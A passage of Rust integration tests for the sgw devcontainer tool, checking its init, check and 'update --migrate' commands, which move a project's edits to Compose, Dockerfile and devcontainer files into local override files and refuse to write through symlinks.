    let out = sgw(&f, &["init", "--force", dir.to_str().unwrap()])
        .output()
        .unwrap();
    let stderr = String::from_utf8_lossy(&out.stderr);
    assert!(!out.status.success(), "{stderr}");
    assert!(
        stderr.contains("+   \"name\": \"example | Dev\","),
        "{stderr}"
    );
    assert!(stderr.contains("add --accept-local"), "{stderr}");
    assert_eq!(
        std::fs::read_to_string(dir.join(".devcontainer/devcontainer.json")).unwrap(),
        before
    );
    let out = sgw(
        &f,
        &["init", "--force", "--accept-local", dir.to_str().unwrap()],
    )
    .output()
    .unwrap();
    assert!(
        out.status.success(),
        "{}",
        String::from_utf8_lossy(&out.stderr)
    );
    let dcj = std::fs::read_to_string(dir.join(".devcontainer/devcontainer.json")).unwrap();
    assert!(dcj.contains("\"name\": \"example | Dev\""), "{dcj}");
    let toml = std::fs::read_to_string(dir.join("sgw.toml")).unwrap();
    assert!(
        toml.contains(&format!(
            "\".devcontainer/devcontainer.json\" = \"{}\"",
            sha(&dcj)
        )),
        "{toml}"
    );
    assert!(
        toml.contains(&format!(
            "\".devcontainer/devcontainer.local.json\" = \"{}\"",
            sha(&std::fs::read_to_string(&local).unwrap())
        )),
        "{toml}"
    );
    let out = sgw(&f, &["update", "--offline"])
        .current_dir(&dir)
        .output()
        .unwrap();
    assert!(String::from_utf8_lossy(&out.stdout).contains("Everything is up to date."));
    // one sgw cannot use: init stops before writing
    std::fs::write(&local, "{\"service\": \"other\"}").unwrap();
    let before = std::fs::read_to_string(dir.join(".devcontainer/devcontainer.json")).unwrap();
    let out = sgw(&f, &["init", "--force", dir.to_str().unwrap()])
        .output()
        .unwrap();
    assert!(!out.status.success());
    assert!(String::from_utf8_lossy(&out.stderr).contains("service"));
    assert_eq!(
        std::fs::read_to_string(dir.join(".devcontainer/devcontainer.json")).unwrap(),
        before
    );
}

/// #741: a Dockerfile.local that compose.local.yml selects, pinned to a base of its own or
/// without the AI tools, is said by `check`: sgw update never moves its base.
#[test]
fn a_dockerfile_local_off_the_project_s_base_is_said() {
    let f = fixture();
    let dir = f._tmp.path().join("dflocal");
    assert!(sgw(&f, &["init", dir.to_str().unwrap()])
        .output()
        .unwrap()
        .status
        .success());
    let dc = dir.join(".devcontainer");
    std::fs::write(
        dc.join("compose.local.yml"),
        "services:\n  dev:\n    build:\n      dockerfile: Dockerfile.local\n",
    )
    .unwrap();
    let check = || {
        let out = sgw(&f, &["check"])
            .current_dir(&dir)
            .env("FAKE_WD", &dc)
            .output()
            .unwrap();
        text(&out).1
    };
    std::fs::write(
        dc.join("Dockerfile.local"),
        "ARG SGW_BASE\nFROM ${SGW_BASE}\nUSER root\nRUN sgw-install-ai\n",
    )
    .unwrap();
    let stderr = check();
    assert!(!stderr.contains("Dockerfile.local"), "{stderr}");
    std::fs::write(
        dc.join("Dockerfile.local"),
        "FROM ghcr.io/amakata/sgw-devcontainer-base:0.3.1\n",
    )
    .unwrap();
    let stderr = check();
    assert!(
        stderr.contains(".devcontainer/Dockerfile.local, which compose.local.yml builds dev from, lacks FROM ${SGW_BASE}, RUN sgw-install-ai"),
        "{stderr}"
    );
}

// ---- #741: sgw update --migrate ----

/// `docker compose config --format json` as Compose 5.8.1 prints it, cut down to what the
/// comparison reads: `name`, then `services` with dev's `build` (context, dockerfile, args) and
/// `environment` as a map, and the gateway's `ports` in the long form.
const COMPOSE_JSON: &str = r#"{"name":"sgw-migrate","services":{"dev":{"build":{"context":"/p/.devcontainer","dockerfile":"Dockerfile"},"environment":{"NEW":"1","PNPM_HOME":"/pnpm-store"}},"sekimore-gw":{"image":"ghcr.io/amakata/sekimore-gw:0.3.1","ports":[{"mode":"ingress","target":8080,"published":"8080","protocol":"tcp"}]}}}"#;

/// A project this sgw wrote, edited where projects edit it: the compose (an environment variable,
/// the gateway's port on every interface, dns removed), the Dockerfile (a step at the end),
/// devcontainer.json (the name, an extension) and post-create.sh (a step at the end).
fn edited_project(f: &Fixture, name: &str) -> PathBuf {
    let dir = f._tmp.path().join(name);
    assert!(sgw(f, &["init", dir.to_str().unwrap()])
        .output()
        .unwrap()
        .status
        .success());
    let dc = dir.join(".devcontainer");
    let edit = |file: &str, from: &str, to: &str| {
        let p = dc.join(file);
        let text = std::fs::read_to_string(&p).unwrap();
        assert!(text.contains(from), "{file}: {from}");
        std::fs::write(&p, text.replacen(from, to, 1)).unwrap();
    };
    edit(
        "docker-compose.yml",
        "      - NODE_OPTIONS=--max-old-space-size=4096\n",
        "      - NODE_OPTIONS=--max-old-space-size=4096\n      - NEW=1\n",
    );
    edit(
        "docker-compose.yml",
        "      - \"127.0.0.1:8080:8080\"\n",
        "      - \"8080:8080\"\n",
    );
    edit("docker-compose.yml", "    dns:\n      - 127.0.0.1\n", "");
    // a compose from before #741: no SGW_BASE
    let compose = dc.join("docker-compose.yml");
    let text = std::fs::read_to_string(&compose).unwrap();
    let kept: Vec<&str> = text
        .split_inclusive('\n')
        .filter(|l| {
            !(l.trim() == "args:"
                || l.contains("# The base image, for a Dockerfile.local")
                || l.trim_start().starts_with("SGW_BASE:"))
        })
        .collect();
    std::fs::write(&compose, kept.concat()).unwrap();
    edit(
        "Dockerfile",
        "WORKDIR /workspace\n",
        "WORKDIR /workspace\nRUN echo mine\n",
    );
    edit(
        "devcontainer.json",
        "\"Secure Dev Environment\"",
        "\"example | Dev\"",
    );
    edit(
        "devcontainer.json",
        "\"esbenp.prettier-vscode\"]",
        "\"esbenp.prettier-vscode\", \"rust-lang.rust-analyzer\"]",
    );
    let pc = dc.join("scripts/post-create.sh");
    let text = std::fs::read_to_string(&pc).unwrap();
    std::fs::write(&pc, format!("{text}make setup\n")).unwrap();
    dir
}

fn migrate(
    f: &Fixture,
    dir: &Path,
    args: &[&str],
    env: &[(&str, &str)],
) -> (Option<i32>, String, String) {
    let mut c = sgw(f, args);
    c.current_dir(dir).env("FAKE_WD", dir.join(".devcontainer"));
    for (k, v) in env {
        c.env(k, v);
    }
    let out = c.output().unwrap();
    let (o, e) = text(&out);
    (out.status.code(), o, e)
}

/// The dry run: what moves where, each file as it would be, and nothing written.
#[test]
fn migrate_shows_what_moves_and_writes_nothing() {
    let f = fixture();
    let dir = edited_project(&f, "mig-dry");
    let dc = dir.join(".devcontainer");
    let local_before = std::fs::read_to_string(dc.join("compose.local.yml")).unwrap();
    let toml_before = std::fs::read_to_string(dir.join("sgw.toml")).unwrap();
    // update points at it
    let (code, _, stderr) = migrate(&f, &dir, &["update", "--apply", "--offline"], &[]);
    assert_eq!(code, Some(1));
    assert!(
        stderr.contains("sgw update --migrate shows what it would move"),
        "{stderr}"
    );
    let plan_lines = [
        "  .devcontainer/docker-compose.yml → .devcontainer/compose.local.yml",
        "      services.dev.environment.NEW: added — moved",
        "      ⚠ services.sekimore-gw.ports: changed — moved whole (!override)",
        "      ⚠ services.dev.dns: removed — removed again (!reset)",
        "  .devcontainer/Dockerfile → .devcontainer/Dockerfile.local",
        "  .devcontainer/devcontainer.json → .devcontainer/devcontainer.local.json",
        "      name: changed — moved",
        "  .devcontainer/scripts/post-create.sh → .devcontainer/scripts/post-create.local.sh",
        "Nothing was written.",
    ];
    // #839: by default the plan and a line for each file, not the files
    let (code, stdout, stderr) = migrate(&f, &dir, &["update", "--migrate"], &[]);
    assert_eq!(code, Some(0), "{stdout}{stderr}");
    for want in plan_lines {
        assert!(stdout.contains(want), "missing {want:?} in {stdout}");
    }
    // Dockerfile.local: the Dockerfile, its first comment two lines, and ARG SGW_BASE
    let dockerfile_lines = std::fs::read_to_string(dc.join("Dockerfile"))
        .unwrap()
        .lines()
        .count()
        + 2;
    for want in [
        "The files it writes (sgw update --migrate --show prints them in full):",
        "  .devcontainer/compose.local.yml: ",
        " lines — services.dev.build, services.dev.environment, services.dev.dns, services.sekimore-gw.ports\n",
        &format!("  .devcontainer/Dockerfile.local: {dockerfile_lines} lines, from .devcontainer/Dockerfile\n"),
        "  .devcontainer/devcontainer.local.json: ",
        " lines — name, customizations.vscode.extensions\n",
        "  .devcontainer/scripts/post-create.local.sh: 5 lines, from .devcontainer/scripts/post-create.sh\n",
    ] {
        assert!(stdout.contains(want), "missing {want:?} in {stdout}");
    }
    for body in [
        "--- ",
        "!reset null",
        "ARG SGW_BASE",
        "make setup",
        "#!/bin/sh",
    ] {
        assert!(!stdout.contains(body), "{body:?} in {stdout}");
    }
    // --show: the files in full
    let (code, stdout, stderr) = migrate(&f, &dir, &["update", "--migrate", "--show"], &[]);
    assert_eq!(code, Some(0), "{stdout}{stderr}");
    for want in plan_lines.into_iter().chain([
        "--- .devcontainer/compose.local.yml",
        "    dns: !reset null",
        "      dockerfile: Dockerfile.local",
        "    ports: !override",
        "--- .devcontainer/Dockerfile.local",
        "ARG SGW_BASE\nFROM ${SGW_BASE}\n",
        "--- .devcontainer/scripts/post-create.local.sh\n#!/bin/sh\n",
        "set -e\nmake setup\n",
        "    - NEW=1\n",
    ]) {
        assert!(stdout.contains(want), "missing {want:?} in {stdout}");
    }
    assert!(!stdout.contains("The files it writes"), "{stdout}");
    // the removal of SGW_BASE, which the project never had, is not one
    assert!(!stdout.contains("args: !reset"), "{stdout}");
    assert!(!stdout.contains("services.dev.build.args"), "{stdout}");
    assert!(!dc.join("Dockerfile.local").exists());
    assert!(!dc.join("devcontainer.local.json").exists());
    assert_eq!(
        std::fs::read_to_string(dc.join("compose.local.yml")).unwrap(),
        local_before
    );
    assert_eq!(
        std::fs::read_to_string(dir.join("sgw.toml")).unwrap(),
        toml_before
    );
    assert!(
        !log(&f).contains("config --format json"),
        "the dry run runs no compose"
    );
}

/// `--apply`: compose says the effective settings are the same with the new files, so the
/// project's files are written and sgw's files count as sgw's; the update then rewrites them.
#[test]
fn migrate_apply_writes_the_project_s_files_once_compose_agrees() {
    let f = fixture();
    let dir = edited_project(&f, "mig-apply");
    let dc = dir.join(".devcontainer");
    let tmp = f._tmp.path().join("host-tmp");
    std::fs::create_dir_all(&tmp).unwrap();
    let (code, stdout, stderr) = migrate(
        &f,
        &dir,
        &["update", "--migrate", "--apply"],
        &[
            ("FAKE_COMPOSE_JSON", COMPOSE_JSON),
            ("TMPDIR", tmp.to_str().unwrap()),
        ],
    );
    assert_eq!(code, Some(0), "{stdout}{stderr}");
    assert!(
        stdout.contains("the settings are the same with the moved files"),
        "{stdout}"
    );
    // compose was asked about the project's files, the baseline under the new compose.local.yml
    // and what is written, by absolute path; the trial files are gone
    let log = log(&f);
    let configs: Vec<&str> = log
        .lines()
        .filter(|l| l.contains("config --format json"))
        .collect();
    assert_eq!(configs.len(), 3, "{log}");
    assert!(
        configs[0].contains(&format!("-f {}", dc.join("compose.local.yml").display())),
        "{}",
        configs[0]
    );
    // the new files from a directory of the host's, not the dev-writable workspace
    for (c, which) in [
        (configs[1], "/baseline-docker-compose.yml"),
        (configs[2], "/written-docker-compose.yml"),
    ] {
        assert!(
            c.contains(&format!("{}/sgw-migrate-", tmp.display()))
                && c.contains(which)
                && c.contains("/compose.local.yml config"),
            "{c}"
        );
        assert!(
            !c.contains(&format!("-f {}", dc.join("compose.local.yml").display())),
            "{c}"
        );
    }
    assert!(configs.iter().all(|c| c.contains("-p sgw-migrate")));
    let left: Vec<_> = std::fs::read_dir(&tmp).unwrap().collect();
    assert!(left.is_empty(), "{left:?}");
    // sgw's files it moved out of are this version's, at the project's tags
    let compose = std::fs::read_to_string(dc.join("docker-compose.yml")).unwrap();
    assert!(
        compose.contains("SGW_BASE: ghcr.io/amakata/sgw-devcontainer-base:"),
        "{compose}"
    );
    assert!(!compose.contains("NEW=1"), "{compose}");
    assert!(!std::fs::read_to_string(dc.join("Dockerfile"))
        .unwrap()
        .contains("RUN echo mine"));
    let local = std::fs::read_to_string(dc.join("compose.local.yml")).unwrap();
    assert!(local.contains("- NEW=1"), "{local}");
    assert!(dc.join("Dockerfile.local").is_file());
    let steps = std::fs::read_to_string(dc.join("scripts/post-create.local.sh")).unwrap();
    assert!(
        steps.starts_with("#!/bin/sh\n") && steps.ends_with("set -e\nmake setup\n"),
        "{steps}"
    );
    let dlocal = std::fs::read_to_string(dc.join("devcontainer.local.json")).unwrap();
    assert!(dlocal.contains("\"example | Dev\""), "{dlocal}");
    // sgw's files are sgw's again: update rewrites them, devcontainer.json from the local file
    let (code, stdout, stderr) = migrate(&f, &dir, &["update", "--offline"], &[]);
    assert_eq!(code, Some(0), "{stdout}{stderr}");
    assert!(!stdout.contains("edited"), "{stdout}");
    // what devcontainer.local.json now gives was not confirmed on this host: shown, and asked
    assert!(
        stdout.contains("+   \"name\": \"example | Dev\","),
        "{stdout}"
    );
    let (code, stdout, stderr) = migrate(&f, &dir, &["update", "--apply", "--offline"], &[]);
    assert_eq!(code, Some(1), "{stdout}{stderr}");
    assert!(stderr.contains("add --accept-local"), "{stderr}");
    let (code, stdout, stderr) = migrate(
        &f,
        &dir,
        &["update", "--apply", "--offline", "--accept-local"],
        &[],
    );
    assert_eq!(code, Some(0), "{stdout}{stderr}");
    let dcj = std::fs::read_to_string(dc.join("devcontainer.json")).unwrap();
    assert!(
        dcj.contains("\"name\": \"example | Dev\"") && dcj.contains("rust-lang.rust-analyzer"),
        "{dcj}"
    );
    assert!(!std::fs::read_to_string(dc.join("Dockerfile"))
        .unwrap()
        .contains("RUN echo mine"));
    let (_, stdout, _) = migrate(&f, &dir, &["update", "--offline"], &[]);
    assert!(stdout.contains("Everything is up to date."), "{stdout}");
    let (_, stdout, _) = migrate(&f, &dir, &["update", "--migrate"], &[]);
    assert!(stdout.contains("nothing to move"), "{stdout}");
}

/// `--apply` writes nothing when compose reads the new files otherwise than the old ones, or
/// cannot read them; the trial files go either way.
#[test]
fn migrate_apply_stops_when_compose_disagrees_or_cannot_say() {
    let f = fixture();
    let dir = edited_project(&f, "mig-differs");
    let dc = dir.join(".devcontainer");
    let toml_before = std::fs::read_to_string(dir.join("sgw.toml")).unwrap();
    let after = COMPOSE_JSON.replace("\"NEW\":\"1\",", "");
    let (code, stdout, stderr) = migrate(
        &f,
        &dir,
        &["update", "--migrate", "--apply"],
        &[
            ("FAKE_COMPOSE_JSON", COMPOSE_JSON),
            ("FAKE_COMPOSE_JSON_AFTER", &after),
        ],
    );
    assert_eq!(code, Some(1), "{stdout}{stderr}");
    assert!(
        stderr.contains("would differ from the project's here"),
        "{stderr}"
    );
    assert!(
        stderr
            .lines()
            .any(|l| l == "  services.dev.environment.NEW"),
        "{stderr}"
    );
    assert!(stderr.contains("Nothing was changed."), "{stderr}");
    assert!(!dc.join("Dockerfile.local").exists());
    assert_eq!(
        std::fs::read_to_string(dir.join("sgw.toml")).unwrap(),
        toml_before
    );
    // the Dockerfile it moves and SGW_BASE are the differences meant
    let moved = COMPOSE_JSON.replace(
        "\"dockerfile\":\"Dockerfile\"}",
        "\"dockerfile\":\"Dockerfile.local\",\"args\":{\"SGW_BASE\":\"ghcr.io/amakata/sgw-devcontainer-base:0.3.1\"}}",
    );
    let (code, stdout, stderr) = migrate(
        &f,
        &dir,
        &["update", "--migrate", "--apply"],
        &[
            ("FAKE_COMPOSE_JSON", COMPOSE_JSON),
            ("FAKE_COMPOSE_JSON_AFTER", &moved),
        ],
    );
    assert_eq!(code, Some(0), "{stdout}{stderr}");
    // compose that cannot be run
    let dir = edited_project(&f, "mig-nocompose");
    let tmp = f._tmp.path().join("host-tmp-fail");
    std::fs::create_dir_all(&tmp).unwrap();
    let (code, _, stderr) = migrate(
        &f,
        &dir,
        &["update", "--migrate", "--apply"],
        &[
            ("FAKE_COMPOSE_FAIL", "1"),
            ("TMPDIR", tmp.to_str().unwrap()),
        ],
    );
    assert_eq!(code, Some(1));
    assert!(
        stderr.contains("Could not compare the effective compose settings"),
        "{stderr}"
    );
    assert!(!dir.join(".devcontainer/Dockerfile.local").exists());
    assert_eq!(std::fs::read_dir(&tmp).unwrap().count(), 0);
}

/// A project still on 0.3.1's compose file, with sgw.toml's record of it: its edit is read
/// against 0.3.1's template, so what sgw changed since (the Web UI published on the loopback
/// only) is not moved as the project's; a change both made is listed and the file not moved;
/// and without a record that matches, only additions move.
#[test]
fn migrate_reads_an_edit_against_the_template_the_project_was_given() {
    let f = fixture();
    let old = std::fs::read_to_string(
        Path::new(env!("CARGO_MANIFEST_DIR")).join("templates/history/0.3.1/docker-compose.yml"),
    )
    .unwrap();
    // 0.3.1 published the Web UI on every interface; this version does not
    assert!(old.contains("      - \"8080:8080\"\n"));
    let project = |name: &str, compose: &str, recorded: &str| -> PathBuf {
        let dir = f._tmp.path().join(name);
        assert!(sgw(&f, &["init", dir.to_str().unwrap()])
            .output()
            .unwrap()
            .status
            .success());
        std::fs::write(dir.join(".devcontainer/docker-compose.yml"), compose).unwrap();
        // sgw.toml as 0.3.1 wrote it: one version, and the sha of each file
        let toml_path = dir.join("sgw.toml");
        let toml = std::fs::read_to_string(&toml_path).unwrap();
        let mut out = String::from("version = \"0.3.1\"\n\n[files]\n");
        let mut in_files = false;
        for line in toml.lines() {
            if line.starts_with('[') {
                in_files = line == "[files]";
            } else if !in_files || line.is_empty() {
                continue;
            } else if line.starts_with("\".devcontainer/docker-compose.yml\" = ") {
                out.push_str(&format!(
                    "\".devcontainer/docker-compose.yml\" = \"{recorded}\"\n"
                ));
            } else {
                out.push_str(line);
                out.push('\n');
            }
        }
        std::fs::write(&toml_path, out).unwrap();
        dir
    };
    let edited = old
        .replace(
            "      - NODE_OPTIONS=--max-old-space-size=4096\n",
            "      - NODE_OPTIONS=--max-old-space-size=4096\n      - NEW=1\n",
        )
        .replace("    dns:\n      - 127.0.0.1\n", "");
    let tmp = f._tmp.path().join("host-tmp-3way");
    std::fs::create_dir_all(&tmp).unwrap();
    let env = [
        ("FAKE_COMPOSE_JSON", COMPOSE_JSON),
        ("TMPDIR", tmp.to_str().unwrap()),
    ];

    // the record matches 0.3.1's template: the project's two edits move, sgw's port does not
    let dir = project("mig-3way", &edited, &sha(&old));
    let (code, stdout, stderr) = migrate(&f, &dir, &["update", "--migrate"], &[]);
    assert_eq!(code, Some(0), "{stdout}{stderr}");
    for want in [
        "      services.dev.environment.NEW: added — moved",
        "      ⚠ services.dev.dns: removed — removed again (!reset)",
    ] {
        assert!(stdout.contains(want), "missing {want:?} in {stdout}");
    }
    assert!(!stdout.contains("sekimore-gw.ports"), "{stdout}");
    assert!(!stdout.contains("SGW_BASE"), "{stdout}");
    let (code, stdout, stderr) = migrate(&f, &dir, &["update", "--migrate", "--apply"], &env);
    assert_eq!(code, Some(0), "{stdout}{stderr}");
    let dc = dir.join(".devcontainer");
    let local = std::fs::read_to_string(dc.join("compose.local.yml")).unwrap();
    assert!(
        local.contains("- NEW=1") && local.contains("dns: !reset"),
        "{local}"
    );
    assert!(!local.contains("8080"), "{local}");
    // sgw's file is this version's at the project's tags (the gateway's from this file, the
    // base's from the Dockerfile): the loopback port, SGW_BASE
    let compose = std::fs::read_to_string(dc.join("docker-compose.yml")).unwrap();
    assert!(
        compose.contains("      - \"127.0.0.1:8080:8080\"\n"),
        "{compose}"
    );
    assert!(compose.contains("sekimore-gw:0.3.1\n"), "{compose}");
    assert!(
        compose.contains("SGW_BASE: ghcr.io/amakata/sgw-devcontainer-base:"),
        "{compose}"
    );
    // compared against 0.3.1's template under the new compose.local.yml
    let log = log(&f);
    let baseline = log
        .lines()
        .find(|l| l.contains("/baseline-docker-compose.yml"))
        .expect("the baseline compared");
    assert!(baseline.contains("/compose.local.yml config"), "{baseline}");
    // recorded as written: the sha of the file on disk, which a later sgw reads as sgw's
    let toml = std::fs::read_to_string(dir.join("sgw.toml")).unwrap();
    assert!(
        toml.contains(&format!(
            "\".devcontainer/docker-compose.yml\" = \"{}\"",
            sha(&compose)
        )),
        "{toml}"
    );
    let (_, stdout, _) = migrate(&f, &dir, &["update", "--offline"], &[]);
    assert!(!stdout.contains("edited"), "{stdout}");

    // the port narrowed by the project as sgw did since: neither its change nor a conflict,
    // listed as this version's
    let same = edited.replace(
        "      - \"8080:8080\"\n",
        "      - \"127.0.0.1:8080:8080\"\n",
    );
    let dir = project("mig-3way-same", &same, &sha(&old));
    let (code, stdout, _) = migrate(&f, &dir, &["update", "--migrate"], &[]);
    assert_eq!(code, Some(0));
    assert!(
        stdout
            .contains("      services.sekimore-gw.ports: changed by you as sgw did since — NOT moved: this version's sgw file has the same change (the gateway's port stays on this host's loopback on both sides: not an isolation change, #785)\n"),
        "{stdout}"
    );
    assert!(!stdout.contains("stays an edit"), "{stdout}");
    assert!(!stdout.contains("ports: !override"), "{stdout}");

    // links dev left in the workspace: replaced, never written through; a directory that is a
    // link stops --apply before anything is written
    let dir = project("mig-3way-links", &edited, &sha(&old));
    let dc = dir.join(".devcontainer");
    let outside = f._tmp.path().join("outside-host-file");
    std::fs::remove_file(dc.join("compose.local.yml")).unwrap();
    std::os::unix::fs::symlink(&outside, dc.join("compose.local.yml")).unwrap();
    let (code, stdout, stderr) = migrate(&f, &dir, &["update", "--migrate", "--apply"], &env);
    assert_eq!(code, Some(0), "{stdout}{stderr}");
    assert!(!outside.exists(), "written through a link");
    assert!(!std::fs::symlink_metadata(dc.join("compose.local.yml"))
        .unwrap()
        .file_type()
        .is_symlink());
    let dir = project("mig-3way-linkdir", &edited, &sha(&old));
    let dc = dir.join(".devcontainer");
    let elsewhere = f._tmp.path().join("elsewhere-scripts");
    std::fs::rename(dc.join("scripts"), &elsewhere).unwrap();
    std::os::unix::fs::symlink(&elsewhere, dc.join("scripts")).unwrap();
    let toml_before = std::fs::read_to_string(dir.join("sgw.toml")).unwrap();
    let (code, _, stderr) = migrate(&f, &dir, &["update", "--migrate", "--apply"], &env);
    assert_eq!(code, Some(1), "{stderr}");
    assert!(
        stderr.contains(".devcontainer/scripts is a link"),
        "{stderr}"
    );
    assert_eq!(
        std::fs::read_to_string(dir.join("sgw.toml")).unwrap(),
        toml_before
    );

    // the port changed by the project too: listed, and the file not moved at all
    let both = edited.replace("      - \"8080:8080\"\n", "      - \"0.0.0.0:8080:8080\"\n");
    let dir = project("mig-3way-both", &both, &sha(&old));
    let (code, stdout, _) = migrate(&f, &dir, &["update", "--migrate"], &[]);
    assert_eq!(code, Some(0));
    assert!(
        stdout
            .contains("⚠ services.sekimore-gw.ports: changed by you and by sgw since — NOT moved"),
        "{stdout}"
    );
    assert!(
        stdout.contains(".devcontainer/docker-compose.yml stays an edit of sgw's file"),
        "{stdout}"
    );
    assert!(
        !stdout.contains("--- .devcontainer/compose.local.yml"),
        "{stdout}"
    );
    // #874: taken as the project's, --apply checks that what it writes has the project's port:
    // a compose that says otherwise of the files written stops it before anything is written
    let take = [
        "update",
        "--migrate",
        "--take-mine",
        "services.sekimore-gw.ports",
        "--apply",
    ];
    let dir = project("mig-3way-take", &both, &sha(&old));
    let dc = dir.join(".devcontainer");
    let compose_before = std::fs::read_to_string(dc.join("docker-compose.yml")).unwrap();
    let local_before = std::fs::read_to_string(dc.join("compose.local.yml")).ok();
    let sgws_port = COMPOSE_JSON.replace(
        r#""published":"8080""#,
        r#""host_ip":"127.0.0.1","published":"8080""#,
    );
    assert_ne!(sgws_port, COMPOSE_JSON);
    let mut with_sgws = env.to_vec();
    with_sgws.push(("FAKE_COMPOSE_JSON_WRITTEN", &sgws_port));
    let (code, stdout, stderr) = migrate(&f, &dir, &take, &with_sgws);
    assert_eq!(code, Some(1), "{stdout}{stderr}");
    assert!(
        stderr.contains("Move these by hand:\n  services.sekimore-gw.ports\n"),
        "{stderr}"
    );
    assert_eq!(
        std::fs::read_to_string(dc.join("docker-compose.yml")).unwrap(),
        compose_before
    );
    assert_eq!(
        std::fs::read_to_string(dc.join("compose.local.yml")).ok(),
        local_before
    );
    // the same answer for the files written: it moves, the project's port as !override
    let (code, stdout, stderr) = migrate(&f, &dir, &take, &env);
    assert_eq!(code, Some(0), "{stdout}{stderr}");
    let local = std::fs::read_to_string(dc.join("compose.local.yml")).unwrap();
    assert!(
        local.contains("    ports: !override\n    - 0.0.0.0:8080:8080\n"),
        "{local}"
    );

    // a record that is not 0.3.1's template (sgw.toml is in the workspace): no baseline, so
    // sgw's port reads as a change that may be sgw's, and nothing of the file moves
    let dir = project("mig-3way-norecord", &edited, &sha("not the template"));
    let (code, stdout, _) = migrate(&f, &dir, &["update", "--migrate"], &[]);
    assert_eq!(code, Some(0));
    assert!(
        stdout.contains("⚠ services.sekimore-gw.ports: NOT moved: sgw.toml does not say"),
        "{stdout}"
    );
    assert!(
        stdout.contains("⚠ services.dev.dns: NOT moved: sgw.toml does not say"),
        "{stdout}"
    );
    // an addition too: it could be a key sgw has since removed
    assert!(
        stdout.contains("      services.dev.environment.NEW: NOT moved: sgw.toml does not say"),
        "{stdout}"
    );
    assert!(!stdout.contains("!reset"), "{stdout}");
    assert!(!stdout.contains("NEW=1"), "{stdout}");
    let local_before = std::fs::read_to_string(dir.join(".devcontainer/compose.local.yml")).ok();
    let (code, _, _) = migrate(&f, &dir, &["update", "--migrate", "--apply"], &env);
    assert_eq!(code, Some(0));
    assert_eq!(
        std::fs::read_to_string(dir.join(".devcontainer/docker-compose.yml")).unwrap(),
        edited,
        "a file not moved is left as it is"
    );
    assert_eq!(
        std::fs::read_to_string(dir.join(".devcontainer/compose.local.yml")).ok(),
        local_before,
        "nothing of it reaches compose.local.yml"
    );
}

/// What it cannot move is said and left; a Dockerfile.local already there stops `--apply`.
#[test]
fn migrate_lists_what_it_cannot_move() {
    let f = fixture();
    let dir = f._tmp.path().join("mig-none");
    assert!(sgw(&f, &["init", dir.to_str().unwrap()])
        .output()
        .unwrap()
        .status
        .success());
    let (code, stdout, _) = migrate(&f, &dir, &["update", "--migrate"], &[]);
    assert_eq!(code, Some(0));
    assert!(
        stdout.contains("No file of sgw's is edited: nothing to move."),
        "{stdout}"
    );
    let dc = dir.join(".devcontainer");
    let squid = dc.join("config/squid/squid.conf.template");
    let text = std::fs::read_to_string(&squid).unwrap();
    std::fs::write(&squid, format!("{text}# mine\n")).unwrap();
    let pc = dc.join("scripts/post-create.sh");
    let text = std::fs::read_to_string(&pc).unwrap();
    std::fs::write(&pc, text.replacen("set -e\n", "set -e\necho early\n", 1)).unwrap();
    let df = dc.join("Dockerfile");
    let text = std::fs::read_to_string(&df).unwrap();
    std::fs::write(&df, format!("{text}RUN echo mine\n")).unwrap();
    std::fs::write(
        dc.join("Dockerfile.local"),
        "ARG SGW_BASE\nFROM ${SGW_BASE}\n",
    )
    .unwrap();
    let (code, stdout, stderr) = migrate(&f, &dir, &["update", "--migrate"], &[]);
    assert_eq!(code, Some(0), "{stdout}{stderr}");
    assert!(
        stdout.contains(".devcontainer/config/squid/squid.conf.template: NOT moved — nothing of the project's replaces it"),
        "{stdout}"
    );
    assert!(
        stdout.contains(
            ".devcontainer/scripts/post-create.sh: changed elsewhere than at its end — NOT moved"
        ),
        "{stdout}"
    );
    assert!(
        stderr.contains(".devcontainer/Dockerfile.local is there already"),
        "{stderr}"
    );
    // #874: it stops every file, and says so
    assert!(
        stderr.contains("--apply writes none of the files: it writes all of them or none"),
        "{stderr}"
    );
    let (code, _, stderr) = migrate(&f, &dir, &["update", "--migrate", "--apply"], &[]);
    assert_eq!(code, Some(1));
    assert!(stderr.contains("Nothing was changed."), "{stderr}");
    assert!(!log(&f).contains("config --format json"));
}

/// What compose is compared on: only the compose file the change moves out of takes this
/// version's template; an unedited one (an older release's, which `update` rewrites anyway) is
/// read as it is, so sgw's own changes since are not taken for the project's.
#[test]
fn migrate_compares_an_unedited_compose_as_it_is() {
    let f = fixture();
    let dir = f._tmp.path().join("mig-dfonly");
    assert!(sgw(&f, &["init", dir.to_str().unwrap()])
        .output()
        .unwrap()
        .status
        .success());
    let dc = dir.join(".devcontainer");
    // an older release's compose, as that release recorded it: not an edit
    let compose = dc.join("docker-compose.yml");
    let older = std::fs::read_to_string(&compose)
        .unwrap()
        .replace("\"127.0.0.1:8080:8080\"", "\"8080:8080\"");
    std::fs::write(&compose, &older).unwrap();
    record(&dir, ".devcontainer/docker-compose.yml", &sha(&older));
    let df = dc.join("Dockerfile");
    let text = std::fs::read_to_string(&df).unwrap();
    std::fs::write(&df, format!("{text}RUN echo mine\n")).unwrap();
    let (code, stdout, stderr) = migrate(
        &f,
        &dir,
        &["update", "--migrate", "--apply"],
        &[("FAKE_COMPOSE_JSON", COMPOSE_JSON)],
    );
    assert_eq!(code, Some(0), "{stdout}{stderr}");
    let log = log(&f);
    let after = log
        .lines()
        .filter(|l| l.contains("config --format json"))
        .nth(1)
        .unwrap_or_else(|| panic!("{log}"))
        .to_string();
    assert!(
        after.contains(&format!("-f {}", compose.display())),
        "the project's own compose file: {after}"
    );
}

/// A change devcontainer.local.json cannot carry (a protected setting) is listed, the rest moves,
/// and the file stays an edit: the next update stops on it instead of dropping it.
#[test]
fn migrate_leaves_a_file_with_an_unmoved_change_as_an_edit() {
    let f = fixture();
    let dir = f._tmp.path().join("mig-protected");
    assert!(sgw(&f, &["init", dir.to_str().unwrap()])
        .output()
        .unwrap()
        .status
        .success());
    let dcj = dir.join(".devcontainer/devcontainer.json");
    let text = std::fs::read_to_string(&dcj).unwrap();
    std::fs::write(
        &dcj,
        text.replace("\"Secure Dev Environment\"", "\"example | Dev\"")
            .replace(
                "\"postStartCommand\": \"sgw-post-start\"",
                "\"postStartCommand\": \"sgw-post-start && make\"",
            ),
    )
    .unwrap();
    let (code, stdout, stderr) = migrate(&f, &dir, &["update", "--migrate", "--apply"], &[]);
    assert_eq!(code, Some(0), "{stdout}{stderr}");
    assert!(
        stdout.contains("postStartCommand: changed — NOT moved"),
        "{stdout}"
    );
    assert!(
        stdout.contains(".devcontainer/devcontainer.json stays an edit of sgw's file"),
        "{stdout}"
    );
    assert!(
        std::fs::read_to_string(dir.join(".devcontainer/devcontainer.local.json"))
            .unwrap()
